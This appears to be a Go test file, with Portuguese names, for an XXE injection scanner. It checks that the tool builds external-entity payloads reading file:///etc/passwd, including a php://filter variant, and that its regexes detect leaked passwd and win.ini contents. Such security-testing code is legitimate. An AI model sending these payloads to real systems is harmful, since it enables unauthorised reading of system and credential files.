package main

import (
	"strings"
	"testing"
)

func TestAssinaturasArquivo(t *testing.T) {
	alvos := alvosPadrao()
	passwd := []byte("root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
	if !alvos[0].re.Match(passwd) {
		t.Error("regex de /etc/passwd não casou linha real")
	}
	win := []byte("; for 16-bit app support\r\n[fonts]\r\n[extensions]\r\n")
	if !alvos[1].re.Match(win) {
		t.Error("regex de win.ini não casou conteúdo real")
	}
	// não pode casar texto comum
	if alvos[0].re.Match([]byte("bem-vindo ao sistema")) {
		t.Error("falso positivo em /etc/passwd")
	}
}

func TestPayloadsTemplateUsuario(t *testing.T) {
	ps := payloadsInBand(`<pedido><nome>&XXE;</nome></pedido>`, "/etc/passwd")
	if len(ps) != 1 {
		t.Fatalf("template deve gerar 1 payload, veio %d", len(ps))
	}
	x := ps[0].xml
	if !strings.Contains(x, "<!DOCTYPE") || !strings.Contains(x, `SYSTEM "file:///etc/passwd"`) {
		t.Errorf("DOCTYPE/entidade ausente: %s", x)
	}
	if !strings.Contains(x, "&xxe;") || strings.Contains(x, "&XXE;") {
		t.Errorf("marcador não substituído: %s", x)
	}
	if !strings.Contains(x, "<pedido>") {
		t.Errorf("estrutura do usuário perdida: %s", x)
	}
}

func TestPayloadsGenericos(t *testing.T) {
	ps := payloadsInBand("", "/etc/passwd")
	if len(ps) < 3 {
		t.Fatalf("poucos envelopes genéricos: %d", len(ps))
	}
	temPHP := false
	for _, p := range ps {
		if !strings.Contains(p.xml, "<!DOCTYPE") || !strings.Contains(p.xml, "&xxe;") {
			t.Errorf("payload sem DOCTYPE/entidade: %s", p.xml)
		}
		if strings.Contains(p.rotulo, "php-filter") {
			temPHP = true
			if !strings.Contains(p.xml, "php://filter") {
				t.Errorf("php-filter sem wrapper: %s", p.xml)
			}
		}
	}
	if !temPHP {
		t.Error("faltou o payload php-filter")
	}
}

func TestGaranteDoctype(t *testing.T) {
	out := garanteDoctype(`<?xml version="1.0"?><r>&xxe;</r>`, `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`)
	if !strings.Contains(out, "?><!DOCTYPE") {
		t.Errorf("DOCTYPE não inserido após prolog: %s", out)
	}
	// sem prolog
	out2 := garanteDoctype(`<r>&xxe;</r>`, `<!DOCTYPE x>`)
	if !strings.HasPrefix(out2, `<?xml version="1.0"?><!DOCTYPE x>`) {
		t.Errorf("prolog+DOCTYPE não prefixado: %s", out2)
	}
}
